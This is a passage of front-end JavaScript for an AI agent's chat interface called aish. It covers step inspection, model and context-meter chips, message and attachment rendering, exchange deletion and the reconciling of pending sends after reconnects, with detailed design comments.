      if (pendingThink >= 0 && d.modelCall) { ids[pendingThink] = `m${d.modelCall}`; pendingThink = -1; }
      return;
    }
    if (cl.contains("step-think")) { thinkCount += 1; ids[i] = `m${thinkCount}`; pendingThink = i; return; }
    if (cl.contains("step-answer")) { ids[i] = "m:last"; pendingThink = -1; return; }
    if (cl.contains("step-trim")) {
      // A seed trim is not a step of its own; it shaped what the first model
      // call started from, which is where the dossier files it. A trim that
      // fired BETWEEN calls is its own step — the same split explain.py makes
      // with MID_TURN_TRIM, and the list has to agree with that one.
      ids[i] = ["mid_task_budget", "overflow_oldest_first", "lost_connection_oldest_first",
                "mid_task_turns", "mid_task_args", "over_budget"]
        .includes(d.policy)
        ? `t${next("t")}`
        : "m1";
      return;
    }
    if (cl.contains("step-steer")) { ids[i] = `s${next("s")}`; return; }
    if (cl.contains("step-harness")) { ids[i] = `h${next("h")}`; return; }
    if (cl.contains("step-outcome")) { ids[i] = `o${next("o")}`; return; }
    if (cl.contains("step-model-error")) { ids[i] = `e${next("e")}`; return; }
    if (cl.contains("step-retry")) { ids[i] = `retry${next("retry")}`; return; }
    if (cl.contains("step-knowledge")) { ids[i] = `k${next("k")}`; return; }
  });
  return ids;
}

function inspectResolve(id, doc) {
  if (id !== "m:last") return id;
  const models = (doc.steps || []).filter((s) => s.kind === "model_call");
  return models.length ? models[models.length - 1].id : null;
}

// Once per card. A failure is not cached, so the next tap tries again — the
// ordinary failure is a phone that was briefly offline. Every read carries the
// signal of the open it serves, so closing the step screen aborts it (#409);
// two taps never share one request, because the second supersedes the first.
function inspectDossier(t, signal) {
  // A running turn re-fetches every time, so a tap reflects the steps completed
  // SINCE the last read; a finished turn is immutable and cached once.
  if (!t.finished) return fetchDossier(t.turnId, signal);
  if (t.dossier) return Promise.resolve(t.dossier);
  return fetchDossier(t.turnId, signal).then((doc) => {
    t.dossier = doc;
    return doc;
  });
}

const STEP_NOT_RECORDED_YET = "not in the record yet — this step is still running";

function inspectStepClick(t, e) {
  const target = e && e.target;
  if (!target || !target.closest) return;
  // A tap on the row's own controls — the held link, a frame, an output box's
  // buttons, the door, a Worth-a-look note — is that control's, not the row's.
  if (target.closest("button, a, img, input, textarea, .out-box, .step-diff, .trace-notes, .trace-explain")) return;
  const row = target.closest(".step");
  if (!row || (t.body.contains && !t.body.contains(row))) return;
  if (e.stopPropagation) e.stopPropagation();
  if (!t.turnId) { showToast("this turn has no record to open yet"); return; }
  const rows = [...t.body.querySelectorAll(".step")];
  const id = inspectKeys(rows)[rows.indexOf(row)];
  if (!id) {
    // A tap on a step always gets an answer (#409, #410). A row the card names
    // no step for is either still running — a live "Thinking…" row: a model
    // call is written to the record only once it returns (`sent`, `reasoning`
    // and `received` all follow success), so there is nothing to fetch yet —
    // or a row that is not joined to any step, like a workspace note.
    showToast(row.classList.contains("running")
      ? STEP_NOT_RECORDED_YET
      : "this row is not matched to a step of the record — there is nothing to open");
    return;
  }
  const land = (doc) => {
    const resolved = inspectResolve(id, doc);
    const step = (doc.steps || []).find((x) => x.id === resolved);
    if (step) { ssOpenDoc(doc, step.id, undefined, t.turnId); return; }
    ssClose();
    showToast(STEP_NOT_RECORDED_YET);
  };
  // A cached record (a finished turn, tapped before) opens with no wait, so no
  // placeholder flashes on the common re-tap; anything else shows it at once.
  if (t.finished && t.dossier) { land(t.dossier); return; }
  ssOpenPending((signal) => inspectDossier(t, signal), land);
}

// [TRACE-CLOSE-END]

function fmtSecs(s) {
  if (s == null) return "";
  if (s < 10) return `${s.toFixed(1)}s`;
  if (s < 60) return `${Math.round(s)}s`;
  return `${Math.floor(s / 60)}m ${Math.round(s % 60)}s`;
}

// [MODEL-LABEL-START]
// The chip names the model the way a person would; the full spec
// stays the chip's identity (`dataset.model`, hover title) and is what the
// picker lists and searches. The provider prefix and the publisher path are
// dropped; `local:` alone comes back as a "(local)" suffix, which drops out
// whole when it does not fit.
// Only these prefixes name a provider; in `qwen3:8b` the colon is Ollama's tag.
const MODEL_PROVIDERS = ["local", "gemini", "openai", "claude", "claude-max"];

function modelChipLabel(spec) {
  const colon = spec.indexOf(":");
  const provider = colon > 0 && MODEL_PROVIDERS.includes(spec.slice(0, colon)) ? spec.slice(0, colon) : "";
  const model = provider ? spec.slice(colon + 1) : spec;
  const name = model.slice(model.lastIndexOf("/") + 1);
  return { name, suffix: provider === "local" ? "(local)" : "" };
}

function showModelName(spec) {
  const el = $("model-name");
  const { name, suffix } = modelChipLabel(spec);
  el.dataset.model = spec;
  el.title = spec;
  $("model-label").textContent = name;
  $("model-suffix").textContent = suffix;
}
// [MODEL-LABEL-END]

function fmtTokens(n) {
  return n >= 1000 ? (n / 1000).toFixed(1) + "k" : String(n);
}

// [CTX-METER-START]
// How full the context window was on the chat's last model call, shown in the
// model chip. The figure is the agent's (`ctx` on the call's thinking /
// thinking_cancel step), so a live turn and a replayed chat read the same
// value; it belongs to the chat on screen and is stashed with its view.
let ctxFill = null;

function ctxMeter(fill) {
  if (!fill || !fill.window || !(fill.used > 0)) return null;
  const raw = (fill.used / fill.window) * 100;
  const pct = raw > 0 && raw < 1 ? "<1%" : Math.round(raw) + "%";
  const estimated = fill.basis === "estimated";
  let title = `${fmtTokens(fill.used)} of ${fmtTokens(fill.window)} tokens in context `
    + "on the last model call";
  if (estimated) {
    title += " — estimated from the request's characters: this backend does not "
      + "report the prompt prefix it reused from its cache, and pictures are not counted";
  }
  if (fill.window_source) title += ` (window: ${fill.window_source})`;
  return { text: (estimated ? "~" : "") + pct, title };
}

function setCtxFill(fill) {
  ctxFill = fill || null;
  const el = $("ctx-meter");
  // A figure measured on another model (the chat was switched since) is not
  // one for the model the chip names. Logs from before the stamp carry none.
  const current = !ctxFill || !ctxFill.model || ctxFill.model === $("model-name").dataset.model;
  const meter = current ? ctxMeter(ctxFill) : null;
  el.hidden = !meter;
  el.textContent = meter ? meter.text : "";
  el.title = meter ? meter.title : "";
  $("model-chip").title = meter ? `switch model · ${meter.title}` : "switch model";
}
// [CTX-METER-END]

// ---- message rendering ---------------------------------------------------
function addMsg(kind, text) {
  const el = document.createElement("div");
  el.className = `msg ${kind}`;
  el.textContent = text;
  messagesEl.appendChild(el);
  scrollToEnd();
  return el;
}

// The prompt that started the current turn, so an error (or a finished answer)
// can offer to re-run it.
let lastUserPrompt = "";
const RERUN_SVG =
  '<svg viewBox="0 0 24 24"><path d="M5 6.5v3.6h3.6M19 17.5v-3.6h-3.6M18.4 9.2A6.5 6.5 0 0 0 6.5 8M5.6 14.8A6.5 6.5 0 0 0 17.5 16" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"/></svg>';

// Regenerate the last answer from scratch (#60): `retry` re-runs the prompt AND
// discards the previous attempt from the model's context, the log, and the
// transcript, so the rerun is not anchored to the old (likely wrong) answer. The
// server cancels a still-running or wedged turn first, so this is safe in every
// state: idle, busy, or stuck after a disruption. The rolled-back transcript
// comes back as a fresh `replay`, so the discarded answer disappears in place.
function rerunPrompt(prompt) {
  if (!prompt) return;
  if (clientBusy) { showToast("can't rerun while working"); return; }
  act({ type: "retry", text: prompt }, { label: "the retry" });
}

// An error message with a Retry button (resends the last prompt, Gemini-style).
function addErrorMsg(text) {
  const wrap = document.createElement("div");
  wrap.className = "msg error error-wrap";
  const body = document.createElement("div");
  body.textContent = text;
  wrap.appendChild(body);
  if (lastUserPrompt) {
    const retry = document.createElement("button");
    retry.type = "button";
    retry.className = "retry-btn";
    retry.innerHTML = RERUN_SVG + "Retry";
    retry.onclick = () => rerunPrompt(lastUserPrompt);
    wrap.appendChild(retry);
  }
  messagesEl.appendChild(wrap);
  scrollToEnd();
  return wrap;
}

// A regenerate control lives only on the MOST RECENT answer (re-runs the last
// prompt as a fresh turn). Branching an arbitrary earlier message is a separate
// feature; this one supersedes itself so only the latest answer carries it.
let lastRegenBtn = null;
function retireRegen() {
  if (lastRegenBtn) { lastRegenBtn.remove(); lastRegenBtn = null; }
}

// Your own prompt bubble: tap-to-recall plus a copy chip underneath (issue
// #39). Copy hands back the prompt minus attachment notes — same text the
// recall paths reuse.
// A compact audit marker for a user-driven workspace change (issue #94):
// "Working directory → <path>" on a /cd, "Trusted <path>" on a dir trust. Same
// row whether emitted live (on_state) or replayed (reconstruct_events). The
// folder glyph is static markup; the path is user data, so it goes in via
// textContent.
function addWorkspaceNote(change, path) {
  const label = change === "cwd" ? "Working directory" : "Trusted directory";
  // During a task, show it INLINE in the activity trace at the moment it
  // happened — exactly like the "You added" steering note — so it sits on the
  // timeline where it occurred, not as a detached row after the answer (#94/#95).
  if (currentTrace) {
    currentTrace.started += 1;
    traceRow(currentTrace, traceSvg("folder", "var(--blue)"), label, abbreviatePath(path));
    updateTraceHead(currentTrace);
    scrollToEnd();
    return;
  }
  // Idle (no live trace): a standalone note, still styled like "You added".
  const el = document.createElement("div");
  el.className = "msg workspace-note";
  const ico = document.createElement("span");
  ico.className = "wsnote-ico";
  ico.innerHTML = FOLDER_SVG;
  const lab = document.createElement("span");
  lab.className = "wsnote-label";
  lab.textContent = label;
  const val = document.createElement("span");
  val.className = "wsnote-path mono";
  val.textContent = abbreviatePath(path);
  el.append(ico, lab, val);
  messagesEl.appendChild(el);
  scrollToEnd();
  return el;
}

// [SYNTHETIC-START]
// A turn aish wrote itself (#171): the restart-recovery note, or the prompt an
// automation triggered a session with. It IS a real turn — it starts a task, so
// every turn side effect still runs — but the human never typed it, so it takes
// the quiet system-note row (the workspace marker's visual language) instead of
// a blue user bubble that would read as their own words.
const SYNTHETIC_LABELS = { resume: "Automatic resume", trigger: "Triggered request" };
// A RESUME ROW SAYS WHAT HAPPENED, NOT WHAT THE MODEL WAS TOLD. The note
// itself is addressed to the model — do not repeat completed steps, here are
// the tool calls that were cut off mid-flight — and it is a page of it, naming
// tools and raw URLs, printed above the answer where he reads. None of it is
// his to act on: he cannot approve, retry or undo any part of it. What he
// needs is the one fact that explains why the transcript above looks half
// finished. The note is still in the log, in full, for `aish explain`.
const RESUME_ROW_TEXT = "aish restarted mid-task and picked up where it left off.";
// A continuation is not always a restart (#387): Retry continues an attempt
// that died with its work in hand — a failed model call, a crash — and "aish
// restarted" would be a false sentence about that. The note's own opening is
// what says which (server.CUT_OFF_NOTE, pinned by test_server's
// TestRetryContinues); anything else keeps the restart line it always had.
const CUT_OFF_NOTE_PREFIX = "[automatic resume] aish's previous attempt at this task was cut off";
const CUT_OFF_ROW_TEXT = "The last attempt was cut off before it answered; aish picked up where it left off.";

function resumeRowText(text) {
  return String(text || "").startsWith(CUT_OFF_NOTE_PREFIX) ? CUT_OFF_ROW_TEXT : RESUME_ROW_TEXT;
}

function addSystemMsg(kind, text) {
  const el = document.createElement("div");
  el.className = "msg system-note";
  const ico = document.createElement("span");
  ico.className = "sysnote-ico";
  ico.innerHTML = kind === "trigger" ? traceSvg("chat", "currentColor") : RERUN_SVG;
  const body = document.createElement("div");
  body.className = "sysnote-body";
  const label = document.createElement("div");
  label.className = "sysnote-label";
  label.textContent = SYNTHETIC_LABELS[kind] || "System";
  const detail = document.createElement("div");
  detail.className = "sysnote-text";
  detail.textContent = kind === "resume" ? resumeRowText(text) : text;
  body.append(label, detail);
  el.append(ico, body);
  messagesEl.appendChild(el);
  scrollToEnd();
  return el;
}
// [SYNTHETIC-END]

// [MSG-STAMP-START]
// When a turn happened (#200). Absolute, never relative: a rail row is
// re-rendered every time you open the list, so "2m" there stays true, but a
// transcript line is written once and read minutes or months later — "2m" would
// become a lie the moment you looked away. The date appears only when it is not
// today, which is the chat-app convention and keeps the common case to four
// characters.
function messageStamp(atSeconds) {
  const ms = (Number(atSeconds) || 0) * 1000;
  if (!ms) return "";
  const date = new Date(ms);
  const time = date.toLocaleTimeString([], { hour: "2-digit", minute: "2-digit", hour12: false });
  const today = dayStart(Date.now());
  const day = dayStart(ms);
  if (day >= today) return time;
  if (day >= today - 6 * DAY_MS) return `${date.toLocaleDateString([], { weekday: "short" })} ${time}`;
  return `${date.toLocaleDateString([], { day: "numeric", month: "short" })} ${time}`;
}

// It goes on the turn's OPENING message, once — not on both halves. A turn's
// two messages are seconds apart, so stamping the answer as well would print
// the same time twice for one exchange; and the answer's row already carries
// how LONG it took, which composes into a whole story: asked at 14:32, took 12s.
function stampTurn(tools, at) {
  const text = messageStamp(at);
  if (!text) return;
  const stamp = document.createElement("span");
  stamp.className = "msg-stamp";
  stamp.textContent = text;
  // PREPENDED, so the chips keep the trailing edge they have always had: the
  // row is right-packed, and appending would have shoved every familiar control
  // leftwards to make room for something you only read occasionally.
  tools.prepend(stamp);
}
// [MSG-STAMP-END]

// [REDACT-START]
// Deleting an exchange (#202). A chat had no eraser at all: the log is
// append-only and replayed whole, so a probe fired at the wrong chat, a message
// half-typed and sent by an autocorrect Return, or a secret pasted into the
// composer stayed there forever — the only tools were deleting the entire chat
// or hand-editing JSONL with the server stopped.
//
// The control lives on the PROMPT because the prompt is what a turn is named by,
// and it deletes the whole exchange: an answer repeats what it was asked, so
// taking away half of one is not a deletion.
//
// It asks BEFORE it deletes, in the shared confirmation modal ([CONFIRM]) —
// which is also where the reasoning lives for why an arm-then-confirm chip was
// not enough. The word is DELETE, not "remove": remove reads as "taken off this
// screen", and what happens here is that the text stops existing.
//
// The chip sits at the START of the row rather than its trailing edge: copy and
// reuse are tapped constantly and without thinking, so they keep the edge a
// thumb lands on by habit, and the destructive one does not.
const REDACT_LABEL = "delete this exchange";

function askDeleteTurn(turn) {
  askConfirm({
    title: "Delete this exchange?",
    // Concretely what goes, in the words the UI itself uses for them —
      // "everything it started" was true and told nobody anything.
    body:
      "Deletes your message, the thinking steps and commands it ran, and the " +
      "answer. Gone from this chat, from what the model remembers, and from " +
      "the offline copies on your devices. This cannot be undone.",
    verb: "Delete",
    action: () => act({ type: "redact", turn }, { label: "deleting that exchange" }),
  });
}

function redactChip(turn) {
  const btn = document.createElement("button");
  btn.type = "button";
  btn.className = "copy-chip redact-chip";
  btn.title = REDACT_LABEL;
  btn.setAttribute("aria-label", REDACT_LABEL);
  btn.append(trashIcon());
  btn.onclick = () => askDeleteTurn(turn);
  return btn;
}

// What is left where the exchange was. A chat must not silently lose a turn:
// the answer above it would read as a reply to nothing, and a deletion you
// can't see is indistinguishable from data quietly going missing.
//
// Deliberately UNDATED. The row sits between two timestamped turns, so its
// position already says when; a number on it reads as "deleted at", which is
// not what any stamp here could mean — the only time available is the deleted
// MESSAGE's, so one number would be claiming two different things.
function addRedactedMsg() {
  const el = document.createElement("div");
  el.className = "msg system-note redacted-note";
  const ico = document.createElement("span");
  ico.className = "sysnote-ico";
  ico.append(trashIcon());
  const body = document.createElement("div");
  body.className = "sysnote-body";
  const label = document.createElement("div");
  label.className = "sysnote-label";
  label.textContent = "Message deleted";
  body.appendChild(label);
  el.append(ico, body);
  messagesEl.appendChild(el);
  scrollToEnd();
  return el;
}
// [REDACT-END]

function addCompactLink(event) {
  const target = event && (event.target || event.session);
  if (!target) return null;
  const el = document.createElement("div");
  el.className = "msg system-note compact-link";
  const body = document.createElement("div");
  body.className = "sysnote-body";
  const label = document.createElement("div");
  label.className = "sysnote-label";
  const verb = event.direction === "to" ? "Compacted into" : "Continued from";
  const extra = event.dropped_turns ? ` (${event.dropped_turns} earlier turn(s) omitted)` : "";
  label.textContent = `${verb}: ${event.title || target}${extra} →`;
  body.appendChild(label);
  el.appendChild(body);
  el.onclick = () => resumeSession(target);
  messagesEl.appendChild(el);
  scrollToEnd();
  return el;
}

// What you attached, shown as what it is: a thumbnail for an image, a named
// chip for anything else. Tapping an image opens it full size through the same
// token-gated /file endpoint the transcript's inline images use — no second
// policy for where a local path may be loaded from. A PDF's chip opens too,
// onto its pages ([PREVIEW]) — an attachment you cannot look at is a file you
// have to take aish's word about.
// One file, drawn — always the same way, wherever in the message it was written
// (#234). `group` is what a swipe moves between: the pictures in THIS message,
// the set in front of the owner.
function attachmentNode(note, group) {
  const src = note.kind === "image" ? imageSrc(note.path) : null;
  if (!src) return attachmentChip(note);
  const thumb = document.createElement("img");
  thumb.className = "msg-attachment-thumb";
  thumb.src = src;
  thumb.alt = note.name;
  thumb.title = note.name;
  // A file that has since been deleted must not leave a broken-image glyph
  // where a photo was: fall back to naming it, which is still true.
  thumb.onerror = () => thumb.replaceWith(attachmentChip(note));
  thumb.onclick = () =>
    openPreview(src, note.name, group, group.findIndex((g) => g.src === src));
  return thumb;
}

function messagePictures(notes) {
  return notes
    .filter((n) => n.kind === "image" && imageSrc(n.path))
    .map((n) => ({ src: imageSrc(n.path), name: n.name, file: n.path }));
}

function attachmentStrip(notes) {
  const strip = document.createElement("div");
  strip.className = "msg-attachments";
  const group = messagePictures(notes);
  for (const note of notes) strip.appendChild(attachmentNode(note, group));
  return strip;
}

function attachmentChip(note) {
  const chip = document.createElement("span");
  chip.className = "msg-attachment-chip";
  // Shortened from the MIDDLE: the end of a file name is where it differs.
  chip.textContent = shortName(note.name);
  chip.title = note.path; // the full name and path stay one hover away
  // Decided by the PATH, not by the note's kind: a PDF outside the uploads dir
  // is logged as a plain "[attached file: …]" and is just as readable. What may
  // actually be served is the server's call either way — /pdf/page scopes a
  // path exactly as /file does.
  chip.classList.add("attachment-openable");
  if (isPdfPath(note.path)) {
    chip.onclick = () => openPdfPreview(note.path, note.name);
  } else {
    // Everything else — a spreadsheet, a zip, the .txt that started as an
    // attachment nobody could do anything with — SAVES. There is nothing to
    // show it in, and a chip that names a file and then refuses to hand it over
    // is worse than no chip. The title says which of the two a tap does, since
    // the two chips look identical.
    chip.title = `Save ${note.name}`;
    chip.onclick = () => saveAttachment(note.path, note.name);
  }
  return chip;
}

function addUserMsg(text, at, turn, real) {
  // The bubble is the RENDERED message: the words, and each file shown as the
  // thing it is rather than as the line that names it — the same relationship
  // Obsidian has between `![[cat.png]]` in the source and the picture in the
  // note. A file between two clauses pushes them apart and sits full size in
  // the gap; every file draws the same way, wherever it was written (#234).
  const parts = messageParts(text, real);
  const notes = parts.filter((p) => p.type === "file").map((p) => p.note);
  // ONE path, always. There used to be a shortcut for the common message with
  // no files — set the bubble's text directly and skip the loop — and when the
  // loop later stopped skipping, every ordinary message rendered its own words
  // TWICE (#235). Two ways to draw the same thing is what allowed that, so
  // there is now one: the bubble starts empty and everything in it comes from
  // `parts`.
  const el = addMsg("user", "");
  const group = messagePictures(notes);
  let strip = null;
  for (const part of parts) {
    if (part.type === "text") {
      strip = null;
      const run = document.createElement("div");
      run.className = "msg-run";
      run.textContent = part.text;
      el.appendChild(run);
    } else {
      // Files written together stay together — two photos sent at once sit
      // side by side, as they always have. A run of text between them ends the
      // group, which is what puts a picture in the gap it was written into.
      if (!strip) {
        strip = document.createElement("div");
        strip.className = "msg-attachments";
        el.appendChild(strip);
      }
      strip.appendChild(attachmentNode(part.note, group));
    }
  }
  if (notes.length && !stripAttachmentNotes(text, real)) el.classList.add("attachments-only");
  const tools = document.createElement("div");
  tools.className = "user-tools";
  // Copy hands back the SOURCE — the words with `![[cat.png]]` still in them —
  // so a message pasted into notes carries its pictures with it and comes back
  // the same shape it left. Reuse hands back the same message as a message:
  // source into the field, files into the strip ([REUSE-PROMPT]). Both read the
  // parse rather than the rendered node, which carries chip text nobody typed.
  const getSource = () => recordSource(messageBody(text, real), notes);
  const getText = () => messageBody(text, real);
  const getNotes = () => notes;
  // A turn id exists only for a turn the server has logged, so a live turn gets
  // its remove control on the next replay rather than a control that would name
  // nothing.
  currentTurnId = turn || "";
  if (turn) tools.append(redactChip(turn));
  tools.append(reuseChip(getText, getNotes), copyChip(getSource, "copy prompt"));
  stampTurn(tools, at);
  messagesEl.appendChild(tools);
  return el;
}

// [PENDING-SEND-START]
// A message you have sent is on screen BEFORE the server says so.
//
// The composer clears the instant the text is handed to the socket, but the
// blue bubble used to be drawn only when the server ECHOED the turn back. On a
// fast link those are the same moment and the distinction is invisible; on a
// slow one the message exists nowhere the user can see for seconds — the
// composer empty, the transcript unchanged — and a long message reads as simply
// lost. That is exactly how it was reported, and the reader was right to
// believe it: nothing on screen said otherwise.
//
// So the bubble is drawn on SEND, in a pending state, and RECONCILED when the
// server's own version arrives. The server's version wins, always: it carries
// the timestamp, the turn id the delete chip needs, and any attachment notes
// the server appended, none of which the client can know. A message the agent
// is too busy to start comes back as a `queued` event instead — same
// reconciliation, different resolution (the queue chip takes over).
//
// If the bubble's DOM is destroyed while still un-acknowledged — a reconnect
// rebuild, a chat switch, a socket that died — the TEXT is not lost. Never an
// automatic resend: the send may well have arrived, and a duplicated
// instruction to an agent that runs shell commands is a worse outcome than a
// message you have to send again by hand.
//
// BUT "the DOM is going away" IS NOT "the message did not arrive", and
// conflating the two is what shipped a duplicate. The text went straight back
// to the composer on every rebuild — and a rebuild is exactly what a RECONNECT
// does, whose very next act is to replay the transcript the server holds. So
// the recovery fired one moment before the definitive answer arrived, the
// answer said "I have your message", and the owner — looking at a toast that
// said it had not been confirmed, with the words back under the cursor — sent
// it again. Two identical instructions, one of them nobody asked for.
//
// So a detached send is HELD, not handed back, and the replay ADJUDICATES it:
// a transcript that contains the message proves it arrived, and only one that
// does not puts the words in the composer. Held text is persisted, so the
// window costs nothing if the tab dies; and if no replay ever comes to settle
// it (still offline), a deadline hands it back rather than holding forever —
// losing what you typed remains the one unacceptable outcome.
const pendingSends = []; // oldest first — {el, tools, status, text, session}

// Detached, unadjudicated sends: [{ text, session }]. Persisted under their own
// key rather than merged into the draft, because a draft is text you are
// WRITING and this is text you already pressed send on — only one of them may
// be silently dropped when it turns out to have arrived.
const HELD_KEY = "aish-held-sends";
let heldSends = [];
let heldTimer = null;

function loadHeldSends() {
  try {
    const raw = JSON.parse(localStorage.getItem(HELD_KEY));
    heldSends = Array.isArray(raw) ? raw.filter((h) => h && h.text) : [];
  } catch { heldSends = []; }
  // A tab that died holding them left the question open, not answered: this
  // one is about to connect and be replayed the same chat, which can still
  // settle them. Give that its chance — the deadline is what guarantees the
  // words come back if it never comes.
  if (heldSends.length) armHeldRelease();
}

function saveHeldSends() {
  try {
    if (heldSends.length) localStorage.setItem(HELD_KEY, JSON.stringify(heldSends));
    else localStorage.removeItem(HELD_KEY);
  } catch { /* private mode: held in memory only, same as the draft */ }
}

function addPendingSend(text) {
  const el = addMsg("user", text);
  el.classList.add("pending");
  const tools = document.createElement("div");
  tools.className = "user-tools pending-send";
  const status = document.createElement("span");
  status.className = "pending-send-status";
  status.textContent = "Sending…";
  tools.appendChild(status);
  messagesEl.appendChild(tools);
  pendingSends.push({ el, tools, status, text, session: currentSession });
  // SENDING IS SEEING. Your own message is output (it is a message in the
  // chat), so the seen stamp has to move past it or the chat you just typed
  // into flags itself unread the moment you leave — for a sentence you wrote
  // (#203). `markSeen` already runs on entering a chat and at `done`; this is
  // the third moment the log outruns the stamp, and it is the one that shows
  // while the turn is still running.
  markSeen(currentSession);
  armPendingSendWatch();
  scrollToEnd(true);
}

// The server has accounted for one of our sends. Matched by TEXT where it can
// be (two messages fired inside one round trip resolve in whatever order the
// server actually took them), falling back to the oldest — the server appends
// attachment notes, so an exact match is not always available.
function resolvePendingSend(text) {
  const bare = stripAttachmentNotes(text || "");
  let index = pendingSends.findIndex((item) => item.text === bare);
  if (index < 0) index = pendingSends.length ? 0 : -1;
  if (index < 0) return;
  const [item] = pendingSends.splice(index, 1);
  item.el.remove();
  item.tools.remove();
  if (!pendingSends.length) { clearTimeout(pendingSendTimer); pendingSendTimer = null; }
}

// Their DOM is going away while they are still un-acknowledged. The bubbles go
// with it; the TEXT is held, not handed back, until something says whether the
// server has it. Nothing is shown and nothing is said here — a rebuild is
// usually a reconnect, and a reconnect is about to answer the question.
function clearPendingSends() {
  if (!pendingSends.length) return;
  clearTimeout(pendingSendTimer);
  pendingSendTimer = null;
  for (const item of pendingSends.splice(0)) {
    item.el.remove();
    item.tools.remove();
    if (item.text) heldSends.push({ text: item.text, session: item.session });
  }
  saveHeldSends();
  armHeldRelease();
}

// A replay is the server's own account of a chat, so it settles every send held
// for that chat: present means it arrived (drop it silently — the transcript
// already shows it), absent means it did not (the words go back to the
// composer). Matched on EXACT text only, never the oldest-pending fallback
// `resolvePendingSend` may use live: a replay carries every message the chat
// ever had, and a positional match against those would "confirm" a send using
// something the user wrote last week.
function adjudicateHeldSends(session, events) {
  if (!heldSends.length) return;
  const arrived = new Set(
    (events || [])
      .filter((e) => e && e.type === "user" && typeof e.text === "string")
      .map((e) => stripAttachmentNotes(e.text))
  );
  const mine = (h) => !h.session || h.session === session;
  const unsent = heldSends.filter((h) => mine(h) && !arrived.has(h.text));
  heldSends = heldSends.filter((h) => !mine(h));
  saveHeldSends();
  returnToComposer(unsent.map((h) => h.text));
  if (!heldSends.length) { clearTimeout(heldTimer); heldTimer = null; }
}

// Nothing came to settle them — still offline, or the reconnect never landed.
// Holding forever would be losing what you typed by a slower route.
const HELD_RELEASE_MS = 12000;

function armHeldRelease() {
  clearTimeout(heldTimer);
  heldTimer = setTimeout(releaseHeldSends, HELD_RELEASE_MS);
}

function releaseHeldSends() {
  clearTimeout(heldTimer);
  heldTimer = null;
  const texts = heldSends.map((h) => h.text);
  heldSends = [];
  saveHeldSends();
  returnToComposer(texts);
}

// Prepended, so it is the next thing you would send. Skips anything already
// sitting there — a release racing an adjudication must not double the words.
function returnToComposer(texts) {
  const lost = (texts || []).filter((text) => text && !input.value.includes(text));
  if (!lost.length) return;
  input.value = [...lost, input.value].filter(Boolean).join("\n\n");
  saveDraft();
  resizeInput();
  showToast(lost.length > 1 ? "messages not confirmed — back in the composer"
                            : "message not confirmed — back in the composer");
}

// A socket that reports OPEN and is not: nothing will ever come back to resolve
// these, so say so rather than spinning "Sending…" indefinitely.
const PENDING_SEND_SLOW_MS = 8000;
let pendingSendTimer = null;

function armPendingSendWatch() {
  clearTimeout(pendingSendTimer);
  pendingSendTimer = setTimeout(() => {
    pendingSendTimer = null;
    if (pendingSends.length) markPendingSendsStalled();
  }, PENDING_SEND_SLOW_MS);
}

function markPendingSendsStalled() {
  for (const item of pendingSends) {
    if (item.status.dataset.stalled) continue;
    item.status.dataset.stalled = "1";
    item.status.textContent = "Still sending — ";
    const retry = document.createElement("button");
    retry.type = "button";
    retry.className = "pending-send-retry";
    retry.textContent = "reconnect";
    retry.onclick = () => reconnect();
    item.status.appendChild(retry);
  }
}
// [PENDING-SEND-END]

function addAnsiMsg(kind, text) {
  const el = document.createElement("div");
  el.className = `msg ${kind}`;
  el.appendChild(ansiFragment(text));
  messagesEl.appendChild(el);
  scrollToEnd();
  return el;
}

// Consecutive stream lines share one block so the output scrolls sideways as a
// whole; any other message ending up last (echo, answer, card) starts a new one.
// The block sits in a wrapper so its copy chip stays put while the pre-formatted
// content scrolls sideways underneath.
function addStreamLine(text) {
  const last = messagesEl.lastElementChild;
  if (last && last.classList.contains("stream-wrap")) {
    const body = last.querySelector(".stream");
    body.appendChild(document.createTextNode("\n"));
    body.appendChild(ansiFragment(text));
    scrollToEnd();
    return body;
  }
  const wrap = document.createElement("div");
  wrap.className = "stream-wrap";
  const body = document.createElement("div");
  body.className = "msg stream";
  body.appendChild(ansiFragment(text));
  wrap.append(copyChip(() => body.textContent, "copy output"), body);
  messagesEl.appendChild(wrap);
  scrollToEnd();
  return body;
}

function nearBottom() {
  return messagesEl.scrollHeight - messagesEl.scrollTop - messagesEl.clientHeight < 120;
}

function scrollToEnd(force) {
  keepTraceLast(); // whatever was just appended, the live status card stays the tail
  if (force || nearBottom()) messagesEl.scrollTop = messagesEl.scrollHeight;
  updateScrollButton();
  updateEmptyHint(); // every content-adding path funnels through here
}

// Is this chat still unused? Workspace notes (a UI /cd, a dir-trust marker) are
// system metadata, not turns — a chat is "fresh" after one. Named separately
// from updateEmptyHint because [SHARES] asks the same question for a different
// reason: whether opening ANOTHER new chat would just leave an empty one behind.
function transcriptIsEmpty() {
  return (
    messagesEl.childElementCount <= 4 &&
    [...messagesEl.children].every((c) => c.classList.contains("workspace-note"))
  );
}

// Empty-state welcome hero (#123): shown only while the transcript is empty.
function updateEmptyHint() {
  // A workspace-note (a UI /cd or dir-trust marker) is system metadata, not a
  // real turn — a fresh chat is still "empty" for onboarding after one, so the
  // welcome hero stays until the user actually sends a message (#135).
  // Fast path: this runs on EVERY content append (scrollToEnd funnels here),
  // and a populated transcript can only be "empty" if it holds nothing but
  // workspace notes — with more than a handful of children it never is, so
  // skip the per-append array spread over hundreds of nodes.
  $("welcome").hidden = !transcriptIsEmpty(); // brand hero on a fresh chat (#123)
}

// iOS Safari settles keyboard-driven layout changes a beat after the gesture;
// the second pass lands the view at the true bottom once heights are final.
function scrollToEndSettled() {
  scrollToEnd(true);
  setTimeout(() => scrollToEnd(true), 120);
}

// Keyboard show/hide resizes the viewport; if the user was reading the tail,
// keep them pinned to it instead of leaving the bottom hidden. iOS standalone
// additionally pans the layout viewport up to reveal the focused input and
// often forgets to pan back on dismissal, leaving a blank band at the bottom
// (#8) — once the visual viewport is full-height again (keyboard gone), snap
// the window home. Never snap while the keyboard is up: the pan is what keeps
// the composer visible above it.
// Whether an editable element has focus. iOS resizes innerHeight while the
// keyboard animates open, so height comparisons alone briefly misread the
// keyboard as closed — but focus always lands before the viewport events, so
// this is the race-free "hands off the viewport" signal.
function editingNow() {
  const el = document.activeElement;
  return Boolean(el && (el.tagName === "TEXTAREA" || el.tagName === "INPUT" || el.isContentEditable));
}

// Keyboard-free viewport height, the baseline for keyboard detection.
// innerHeight cannot be the reference: on current iOS it tracks the *visual*
// viewport, so with the keyboard settled vv.height === innerHeight (device
// telemetry: both 543 with the pan at 351) and any vv-vs-innerHeight
// comparison reads the keyboard as closed. Refreshed whenever no editable is
// focused and no pan is active, which also tracks rotation and browser-chrome
// changes.
